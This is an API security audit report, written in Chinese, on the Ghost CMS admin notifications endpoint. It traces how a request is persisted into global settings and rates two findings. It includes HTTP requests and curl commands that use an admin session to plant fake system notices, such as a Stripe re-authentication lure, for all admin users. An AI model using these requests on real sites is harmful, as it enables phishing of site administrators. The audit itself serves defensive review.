# 接口审计报告

## 1. 审计入口
- 审计函数：`api.notifications.add`
- 路由/URL：`POST /ghost/api/admin/notifications`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):236
  - [notifications.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/notifications.js):20
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `notifications[]` | JSON body | array<object> | 是 | 新增通知对象 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 不可用 |
| 设置存储 | `settings.notifications` | 服务端持久化 | JSON array | 间接受控 | 写入全局设置 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):236 注册：`router.post('/notifications', mw.authAdminApi, http(api.notifications.add));`
2. `notifications` 不在 integration token allowlist 中，因此 integration token 被路由层拒绝。
3. endpoint 在 [notifications.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/notifications.js):20：
   - 调用 `notifications.add({notifications: frame.data.notifications})`
   - 若有新通知，则通过 `settingsBREADService.edit([{key:'notifications', value: ...}], internalContext)` 持久化全局通知数组
4. `Notifications.add()` 在 [notifications.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/notifications/notifications.js):113：
   - 给通知补默认字段：`dismissible/location/status/id/createdAtVersion`
   - 去重
   - 如包含 release notification，会移除已有 release notifications
5. 该接口本质是写全局 settings 中的通知数组。

## 4. 漏洞列表

### 漏洞 1: 后台会话可写入全局通知，形成持久化 UI 内容投放面
- 结论：存在
- 漏洞等级：中高
- 漏洞原理：
  该接口会把调用方提供的通知对象持久化到全局 settings。攻击者拿到后台会话后，可以向管理后台投放伪造系统通知，诱导管理员点击恶意链接或执行错误操作。
- 漏洞触发数据流：
  `POST /ghost/api/admin/notifications`
  -> `api.notifications.add`
  -> `notifications.add({notifications})`
  -> `settingsBREADService.edit(key='notifications', value=allNotifications+newNotifications)`
  -> 全局设置持久化
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/notifications HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{
  "notifications": [{
    "custom": true,
    "message": "Please re-authenticate your Stripe account",
    "location": "top"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Cookie: ghost-admin-api-session=SESSION' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/notifications' \
  --data '{"notifications":[{"custom":true,"message":"Please re-authenticate your Stripe account","location":"top"}]}'
```
- 影响：
  可在管理后台形成持久化社会工程内容投放面。
- 利用前提：
  需要后台会话或 staff token。
- 现有防护：
  integration token 被拒绝；重复 ID 会去重。
- 绕过/失败原因分析：
  去重不能缓解恶意新通知的投放。

### 漏洞 2: 写入的是全局 `settings.notifications`，影响范围跨用户
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  endpoint 不是写当前用户私有通知，而是通过 `settingsBREADService.edit` 改全局 settings。被利用后，影响面不是单一操作者，而是所有相关后台用户。
- 漏洞触发数据流：
  request
  -> `notifications.add()`
  -> `settingsBREADService.edit([{key:'notifications', value: ...}], internalContext)`
  -> settings 持久化
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/notifications HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{
  "notifications": [{
    "custom": true,
    "message": "System maintenance required"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Cookie: ghost-admin-api-session=SESSION' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/notifications' \
  --data '{"notifications":[{"custom":true,"message":"System maintenance required"}]}'
```
- 影响：
  可对所有后台用户同步投放误导信息。
- 利用前提：
  需要后台权限。
- 现有防护：
  需要通过 Admin API 鉴权。
- 绕过/失败原因分析：
  这是设计上的全局写入面。

## 5. 待验证点
- 通知 message/link 是否在前端经过严格转义。

## 6. 结论
该接口不是 integration token 面，但它是明显的全局后台内容投放入口，适合在后台会话失陷场景重点关注。
